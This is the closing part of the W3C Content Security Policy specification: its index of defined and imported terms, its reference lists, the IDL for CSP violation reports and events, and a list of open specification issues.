- dfn for content security policy object, in § 2.2
- dfn for violation, in § 2.4
- dict-member for CSPViolationReportBody, in § 5
- dict-member for SecurityPolicyViolationEventInit, in § 5.1
-  documentURI
- attribute for SecurityPolicyViolationEvent, in § 5.1
- dict-member for SecurityPolicyViolationEventInit, in § 5.1
-  documentURL
- dfn for csp hash report body, in § 5
- dict-member for CSPViolationReportBody, in § 5
- Does url match expression in origin with redirect count?, in § 6.7.2.7
-  effective directive
- dfn for request, in § 6.8.1
- dfn for violation, in § 2.4
-  effectiveDirective
- attribute for SecurityPolicyViolationEvent, in § 5.1
- dict-member for CSPViolationReportBody, in § 5
- dict-member for SecurityPolicyViolationEventInit, in § 5.1
- element, in § 2.4
- "enforce", in § 5.1
- enforced, in § 4.2
- EnsureCSPDoesNotBlockStringCompilation(realm, parameterStrings, bodyString, codeString, compilationType, parameterArgs, bodyArg), in § 4.4
- EnsureCSPDoesNotBlockWasmByteCompilationrealm, in § 4.5
- Fetch directives, in § 6.1
- font-src, in § 6.1.4
- form-action, in § 6.4.1
- frame-ancestors, in § 6.4.2
- frame-src, in § 6.1.5
- global object, in § 2.4
- hash, in § 5
- hash-algorithm, in § 2.3.1
- hash-source, in § 2.3.1
- host-char, in § 2.3.1
- host-part, in § 2.3.1
- host-part match, in § 6.7.2.10
- host-source, in § 2.3.1
- img-src, in § 6.1.6
- initialization, in § 2.3
- inline check, in § 2.3
- Is base allowed for document?, in § 6.3.1
- keyword-source, in § 2.3.1
- line number, in § 2.4
-  lineNumber
- attribute for SecurityPolicyViolationEvent, in § 5.1
- dict-member for CSPViolationReportBody, in § 5
- dict-member for SecurityPolicyViolationEventInit, in § 5.1
- manifest-src, in § 6.1.7
- media-src, in § 6.1.8
- monitored, in § 4.2
- name, in § 2.3
- navigation response check, in § 2.3
- nonce-source, in § 2.3.1
- 'none', in § 2.3.1
- object-src, in § 6.1.9
- optional-ascii-whitespace, in § 2.1
-  originalPolicy
- attribute for SecurityPolicyViolationEvent, in § 5.1
- dict-member for CSPViolationReportBody, in § 5
- dict-member for SecurityPolicyViolationEventInit, in § 5.1
- parse a response’s Content Security Policies, in § 2.2.2
- parse a serialized CSP, in § 2.2.1
- Parse response’s Content Security Policies, in § 2.2.1
- path-part, in § 2.3.1
- path-part match, in § 6.7.2.12
- policies, in § 2.2
-  policy
- definition of, in § 2.2
- dfn for violation, in § 2.4
- port-part, in § 2.3.1
- port-part matches, in § 6.7.2.11
- post-request check, in § 2.3
- Potentially report hash, in § 4.1.3
- pre-navigation check, in § 2.3
- pre-request check, in § 2.3
-  referrer
- attribute for SecurityPolicyViolationEvent, in § 5.1
- dfn for violation, in § 2.4
- dict-member for CSPViolationReportBody, in § 5
- dict-member for SecurityPolicyViolationEventInit, in § 5.1
- "report", in § 5.1
- Report Content Security Policy violations for request, in § 4.1
- 'report-sample', in § 2.3.1
- 'report-sha256', in § 2.3.1
- 'report-sha384', in § 2.3.1
- 'report-sha512', in § 2.3.1
- report-to, in § 6.5.2
- report-uri, in § 6.5.1
- required-ascii-whitespace, in § 2.1
- resource, in § 2.4
- Run CSP initialization for a Document, in § 4.2
- Run CSP initialization for a global object, in § 4.2.5
-  sample
- attribute for SecurityPolicyViolationEvent, in § 5.1
- dfn for violation, in § 2.4
- dict-member for CSPViolationReportBody, in § 5
- dict-member for SecurityPolicyViolationEventInit, in § 5.1
- sandbox, in § 6.3.2
- scheme-part, in § 2.3.1
- scheme-part match, in § 6.7.2.9
- scheme-source, in § 2.3.1
- script-src, in § 6.1.10
- script-src-attr, in § 6.1.12
- script-src-elem, in § 6.1.11
- securitypolicyviolation, in § 5.5
- SecurityPolicyViolationEvent, in § 5.1
- SecurityPolicyViolationEventDisposition, in § 5.1
- SecurityPolicyViolationEventInit, in § 5.1
- SecurityPolicyViolationEvent(type), in § 5.1
- SecurityPolicyViolationEvent(type, eventInitDict), in § 5.1
- 'self', in § 2.3.1
- self-origin, in § 2.2
- serialized CSP, in § 2.2
- serialized CSP list, in § 2.2
- serialized directive, in § 2.3
- serialized-directive, in § 2.3
- serialized-policy, in § 2.2
- serialized-policy-list, in § 2.2
- serialized source list, in § 2.3.1
- serialized-source-list, in § 2.3.1
- Should element’s inline type behavior be blocked by Content Security Policy?, in § 4.2.2
- Should navigation request of type be blocked by Content Security Policy?, in § 4.2.3
- Should navigation response to navigation request of type in target be blocked by Content Security Policy?, in § 4.2.4
- Should request be blocked by Content Security Policy?, in § 4.1.1
- Should response to request be blocked by Content Security Policy?, in § 4.1.2
- source, in § 2.2
- source expression, in § 2.3.1
- source-expression, in § 2.3.1
- source file, in § 2.4
-  sourceFile
- attribute for SecurityPolicyViolationEvent, in § 5.1
- dict-member for CSPViolationReportBody, in § 5
- dict-member for SecurityPolicyViolationEventInit, in § 5.1
- source lists, in § 2.3.1
- status, in § 2.4
-  statusCode
- attribute for SecurityPolicyViolationEvent, in § 5.1
- dict-member for CSPViolationReportBody, in § 5
- dict-member for SecurityPolicyViolationEventInit, in § 5.1
- 'strict-dynamic', in § 2.3.1
- style-src, in § 6.1.13
- style-src-attr, in § 6.1.15
- style-src-elem, in § 6.1.14
- subresourceURL, in § 5
- 'trusted-types-eval', in § 2.3.1
- type, in § 5
- 'unsafe-allow-redirects', in § 2.3.1
- 'unsafe-eval', in § 2.3.1
- 'unsafe-hashes', in § 2.3.1
- 'unsafe-inline', in § 2.3.1
- 'unsafe-webtransport-hashes', in § 2.3.1
- url, in § 2.4
- value, in § 2.3
-  violatedDirective
- attribute for SecurityPolicyViolationEvent, in § 5.1
- dict-member for SecurityPolicyViolationEventInit, in § 5.1
- violation, in § 2.4
- 'wasm-unsafe-eval', in § 2.3.1
- webrtc, in § 6.2.1
- webrtc pre-connect check, in § 2.3
- worker-src, in § 6.2.2

### Terms defined by reference

-  [CSS-CASCADE-6] defines the following terms:
- @import
-  [CSSOM] defines the following terms:
- insert a CSS rule
- parse a CSS declaration block
- parse a CSS rule
- parse a group of selectors
-  [DOM] defines the following terms:
- Document
- Element
- Event
- EventInit
- EventTarget
- attribute list
- bubbles
- composed
- connected
- fire an event
- origin
- shadow-including root
- target
- URL
-  [ECMA262] defines the following terms:
- Function()
- HostEnsureCanCompileStrings()
- eval()
- realm
-  [ENCODING] defines the following terms:
- UTF-8 encode
-  [FETCH] defines the following terms:
- body (for request)
- body (for response)
- client
- credentials mode
- cryptographic nonce metadata
- current URL
- destination
- extracting header list values
- fetch
- header list (for request)
- header list (for response)
- HTTP(S) scheme
- initiator
- integrity metadata
- is local
- keepalive
- local scheme
- main fetch
- method
- mode
- network error
- origin
- parser metadata
- policy container
- redirect count
- redirect mode
- request
- response
- script-like
- traversable for user prompts
- URL (for request)
- URL (for response)
- WebTransport-hash list
-  [HTML] defines the following terms:
- "parser-inserted"
- SharedWorker
- Window
- Worker
- WorkerGlobalScope
- WorkletGlobalScope
- a
- active sandboxing flag set
- an iframe srcdoc document
- ASCII serialization of an origin
- associated Document
- attempt to populate the history entry's document
- base
- child navigable
- container document
- content
- content security policy state
- CORS-same-origin
- create and initialize a new document object
- create navigation params by fetching
- CSP list
- CSP-derived sandboxing flags
- current settings object
- data
- duplicate-attribute
- embed
- environment settings object
- frame
- global object
- global object (for environment settings object)
- global object (for realm)
- href
- http-equiv
- iframe
- link
- meta
- navigable
- node navigable
- nonce
- object
- opaque origin
- origin
- origin (for environment settings object)
- parse a sandboxing directive
- parse error
- parser-inserted
- ping
- plugin
- policy container
- policy container (for Document)
- policy container (for environment settings object)
- preconnect
- prefetch
- prepare the script element
- queue a task
- relevant settings object
- run a worker
- same origin
- sandbox
- sandboxed origin browsing context flag
- sandboxed scripts browsing context flag
- sandboxing flag set
- scheme
- script
- set the frozen base URL
- setInterval(handler, timeout, ...arguments)
- setTimeout(handler, timeout, ...arguments)
- style
- The document's referrer
- update a style block
- X-Frame-Options
-  [INFRA] defines the following terms:
- append
- ASCII case-insensitive
- ASCII digit
- ASCII lowercase
- ASCII string
- ASCII whitespace
- byte sequence
- collecting a sequence of code points
- concatenation
- contain
- continue
- convert
- ends with
- for each
- INFRA
- is
- is empty
- is not empty
- isomorphic decode
- iterate
- list
- ordered map
- ordered set
- serialize an Infra value to JSON bytes
- set
- size
- split a string on ASCII whitespace
- starts with
- strictly split a string
- string
- strip leading and trailing ASCII whitespace
- struct
- the range
-  [REPORTING] defines the following terms:
- report type
- visible to reportingobservers
-  [REPORTING-1] defines the following terms:
- ReportBody
- endpoint
- generate and queue a report
-  [RFC3986] defines the following terms:
- path-absolute
- scheme
- uri-reference
-  [RFC4648] defines the following terms:
- base64 encoding
- base64url encoding
-  [RFC5234] defines the following terms:
- ALPHA
- DIGIT
- VCHAR
-  [RFC9110] defines the following terms:
- OWS
- representation
- resource representation
- token
-  [SERVICE-WORKERS] defines the following terms:
- ServiceWorker
-  [SHA2] defines the following terms:
- SHA-256
- SHA-384
- SHA-512
-  [SRI] defines the following terms:
- applying algorithm to bytes
- parse metadata
-  [TRUSTED-TYPES] defines the following terms:
- TrustedScript
- data
- does sink type require trusted types?
- get trusted type compliant string
-  [URL] defines the following terms:
- URL
- base URL
- default port
- domain
- fragment
- host
- host (for URL)
- origin
- password
- path
- percent-decode
- port (for URL)
- port (for url)
- scheme
- URL
- URL parser
- URL path serializer
- URL serializer
- username
-  [WEBASSEMBLY-JS-API] defines the following terms:
- WebAssembly.CompileError
- WebAssembly.compile()
- WebAssembly.instantiate()
- new WebAssembly.Module()
-  [WEBASSEMBLY-JS-CSP-PROPOSAL] defines the following terms:
- HostEnsureCanCompileWasmBytes()
-  [WEBASSEMBLY-WEB-API] defines the following terms:
- WebAssembly.compileStreaming()
- WebAssembly.instantiateStreaming()
-  [WEBIDL] defines the following terms:
- DOMString
- EvalError
- Exposed
- USVString
- implements
- unsigned long
- unsigned short
-  [WEBRTC] defines the following terms:
- administratively-prohibited

## References


### Normative References

[CSS-CASCADE-6]
Elika Etemad; Miriam Suzanne; Tab Atkins Jr.. CSS Cascading and Inheritance Level 6. URL: https://drafts.csswg.org/css-cascade-6/
[CSSOM]
Daniel Glazman; Emilio Cobos Álvarez. CSS Object Model (CSSOM). URL: https://drafts.csswg.org/cssom/
[DOM]
Anne van Kesteren. DOM Standard. Living Standard. URL: https://dom.spec.whatwg.org/
[ECMA262]
Brian Terlson; Allen Wirfs-Brock. ECMAScript® Language Specification. URL: https://tc39.github.io/ecma262/
[ENCODING]
Anne van Kesteren. Encoding Standard. Living Standard. URL: https://encoding.spec.whatwg.org/
[FETCH]
Anne van Kesteren. Fetch Standard. Living Standard. URL: https://fetch.spec.whatwg.org/
[HTML]
Anne van Kesteren; et al. HTML Standard. Living Standard. URL: https://html.spec.whatwg.org/multipage/
[INFRA]
Anne van Kesteren; Domenic Denicola. Infra Standard. Living Standard. URL: https://infra.spec.whatwg.org/
[REPORTING]
Ilya Grigorik; Mike West. Reporting API. URL: https://wicg.github.io/reporting/
[REPORTING-1]
Douglas Creager; Ian Clelland; Mike West. Reporting API. URL: https://w3c.github.io/reporting/
[RFC2119]
S. Bradner. Key words for use in RFCs to Indicate Requirement Levels. March 1997. Best Current Practice. URL: https://datatracker.ietf.org/doc/html/rfc2119
[RFC3492]
A. Costello. Punycode: A Bootstring encoding of Unicode for Internationalized Domain Names in Applications (IDNA). March 2003. Proposed Standard. URL: https://www.rfc-editor.org/info/rfc3492/
[RFC3864]
G. Klyne; M. Nottingham; J. Mogul. Registration Procedures for Message Header Fields. September 2004. Best Current Practice. URL: https://www.rfc-editor.org/info/rfc3864/
[RFC3986]
T. Berners-Lee; R. Fielding; L. Masinter. Uniform Resource Identifier (URI): Generic Syntax. January 2005. Internet Standard. URL: https://www.rfc-editor.org/info/rfc3986/
[RFC4648]
S. Josefsson. The Base16, Base32, and Base64 Data Encodings. October 2006. Proposed Standard. URL: https://www.rfc-editor.org/info/rfc4648/
[RFC5234]
D. Crocker, Ed.; P. Overell. Augmented BNF for Syntax Specifications: ABNF. January 2008. Internet Standard. URL: https://www.rfc-editor.org/info/rfc5234/
[RFC7762]
M. West. Initial Assignment for the Content Security Policy Directives Registry. January 2016. Informational. URL: https://www.rfc-editor.org/info/rfc7762/
[RFC8288]
M. Nottingham. Web Linking. October 2017. Proposed Standard. URL: https://httpwg.org/specs/rfc8288.html
[RFC9110]
R. Fielding, Ed.; M. Nottingham, Ed.; J. Reschke, Ed.. HTTP Semantics. June 2022. Internet Standard. URL: https://httpwg.org/specs/rfc9110.html
[SERVICE-WORKERS]
Monica CHINTALA; Yoshisato Yanagisawa. Service Workers Nightly. URL: https://w3c.github.io/ServiceWorker/
[SRI]
Frederik Braun. Subresource Integrity. URL: https://w3c.github.io/webappsec-subresource-integrity/
[TRUSTED-TYPES]
Krzysztof Kotowicz. Trusted Types. URL: https://w3c.github.io/trusted-types/dist/spec/
[URL]
Anne van Kesteren. URL Standard. Living Standard. URL: https://url.spec.whatwg.org/
[WEBIDL]
Edgar Chen; Timothy Gu. Web IDL Standard. Living Standard. URL: https://webidl.spec.whatwg.org/
[WEBRTC]
Cullen Jennings; et al. WebRTC: Real-Time Communication in Browsers. URL: https://w3c.github.io/webrtc-pc/

### Non-Normative References

[APPMANIFEST]
Marcos Caceres; Daniel Murphy; Christian Liebel. Web Application Manifest. URL: https://w3c.github.io/manifest/
[BEACON]
Ilya Grigorik; Alois Reitbauer. Beacon. URL: https://w3c.github.io/beacon/
[CSP2]
Mike West; Adam Barth; Daniel Veditz. Content Security Policy Level 2. URL: https://w3c.github.io/webappsec-csp/
[CSS-ABUSE]
Chris Evans. Generic cross-browser cross-domain theft. 28 December 2009. URL: https://scarybeastsecurity.blogspot.com/2009/12/generic-cross-browser-cross-domain.html
[EVENTSOURCE]
Ian Hickson. Server-Sent Events. URL: https://html.spec.whatwg.org/multipage/server-sent-events.html
[FILEDESCRIPTOR-2015]
filedescriptor. CSP 2015. 23 November 2015. URL: https://blog.innerht.ml/csp-2015/#danglingmarkupinjection
[H5SC3]
Mario Heiderich. H5SC Minichallenge 3: "Sh*t, it's CSP!". URL: https://github.com/cure53/XSSChallengeWiki/wiki/H5SC-Minichallenge-3:-%22Sh*t,-it%27s-CSP!%22
[HTML-DESIGN]
Anne Van Kesteren; Maciej Stachowiak. HTML Design Principles. URL: https://www.w3.org/TR/html-design-principles/
[LONG-LIVE-CSP]
Lukas Weichselbaum; et al. CSP Is Dead, Long Live CSP! On the Insecurity of Whitelists and the Future of Content Security Policy. 24 October 2016. URL: https://dl.acm.org/doi/10.1145/2976749.2978363
[MIX]
Emily Stark; Mike West; Carlos IbarraLopez. Mixed Content. URL: https://w3c.github.io/webappsec-mixed-content/
[TIMING]
Paul Stone. Pixel Perfect Timing Attacks. URL: https://owasp.org/www-pdf-archive/HackPra_Allstars-Browser_Timing_Attacks_-_Paul_Stone.pdf
[UISECURITY]
Brad Hill. User Interface Security and the Visibility API. URL: https://w3c.github.io/webappsec-uisecurity/index.html
[UPGRADE-INSECURE-REQUESTS]
Mike West. Upgrade Insecure Requests. URL: https://w3c.github.io/webappsec-upgrade-insecure-requests/
[WEBDEV-STRICTCSP]
Lukas Weichselbaum. Mitigate cross-site scripting (XSS) with a strict Content Security Policy (CSP). 15 March 2021. URL: https://web.dev/strict-csp/
[WEBSOCKETS]
Adam Rice. WebSockets Standard. Living Standard. URL: https://websockets.spec.whatwg.org/
[XHR]
Anne van Kesteren. XMLHttpRequest Standard. Living Standard. URL: https://xhr.spec.whatwg.org/
[XSLT]
James Clark. XSL Transformations (XSLT) Version 1.0. 16 November 1999. REC. URL: https://www.w3.org/TR/xslt-10/

## IDL Index


```
dictionary CSPViolationReportBody : ReportBody {
  USVString documentURL;
  USVString? referrer;
  USVString? blockedURL;
  DOMString effectiveDirective;
  DOMString originalPolicy;
  USVString? sourceFile;
  DOMString? sample;
  SecurityPolicyViolationEventDisposition disposition;
  unsigned short statusCode;
  unsigned long? lineNumber;
  unsigned long? columnNumber;
};

enum SecurityPolicyViolationEventDisposition {
  "enforce", "report"
};

[Exposed=(Window,Worker)]
interface SecurityPolicyViolationEvent : Event {
    constructor(DOMString type, optional SecurityPolicyViolationEventInit eventInitDict = {});
    readonly    attribute USVString      documentURI;
    readonly    attribute USVString      referrer;
    readonly    attribute USVString      blockedURI;
    readonly    attribute DOMString      effectiveDirective;
    readonly    attribute DOMString      violatedDirective; // historical alias of effectiveDirective
    readonly    attribute DOMString      originalPolicy;
    readonly    attribute USVString      sourceFile;
    readonly    attribute DOMString      sample;
    readonly    attribute SecurityPolicyViolationEventDisposition      disposition;
    readonly    attribute unsigned short statusCode;
    readonly    attribute unsigned long  lineNumber;
    readonly    attribute unsigned long  columnNumber;
};

dictionary SecurityPolicyViolationEventInit : EventInit {
    USVString      documentURI = "";
    USVString      referrer = "";
    USVString      blockedURI = "";
    DOMString      violatedDirective = "";
    DOMString      effectiveDirective = "";
    DOMString      originalPolicy = "";
    USVString      sourceFile = "";
    DOMString      sample = "";
    SecurityPolicyViolationEventDisposition disposition = "enforce";
    unsigned short statusCode = 0;
    unsigned long  lineNumber = 0;
    unsigned long  columnNumber = 0;
};


```


## Issues Index


 Is this kind of thing specified anywhere? I didn’t see anything that looked useful in [ECMA262]. ↵
 How, exactly, do we get the status code? We don’t actually store it anywhere. ↵
 Stylesheet loading is not yet integrated with Fetch in WHATWG’s HTML. [whatwg/html Issue #968] ↵
 This needs to be better explained. [w3c/webappsec-csp Issue #212] ↵
 Do something interesting to the execution context in order to lock down interesting CSSOM algorithms. I don’t think CSSOM gives us any hooks here, so let’s work with them to put something reasonable together. ↵
 We need some sort of hook in HTML to record this error if we’re planning on using it here. [whatwg/html Issue #3257] ↵
 This processing is meant to mitigate the risk of dangling markup attacks that steal the nonce from an existing element in order to load injected script. It is fairly expensive, however, as it requires that we walk through all attributes and their values in order to determine whether the script should execute. Here, we try to minimize the impact by doing this check only for `script` elements when a nonce is present, but we should probably consider this algorithm as "at risk" until we know its impact. [w3c/webappsec-csp Issue #98] ↵
 Currently the HTML spec’s parsing algorithm removes this information before the § 6.7.3.1 Is element nonceable? algorithm can be run which makes it impossible to actually detect duplicate attributes. [whatwg/html Issue #3257] ↵
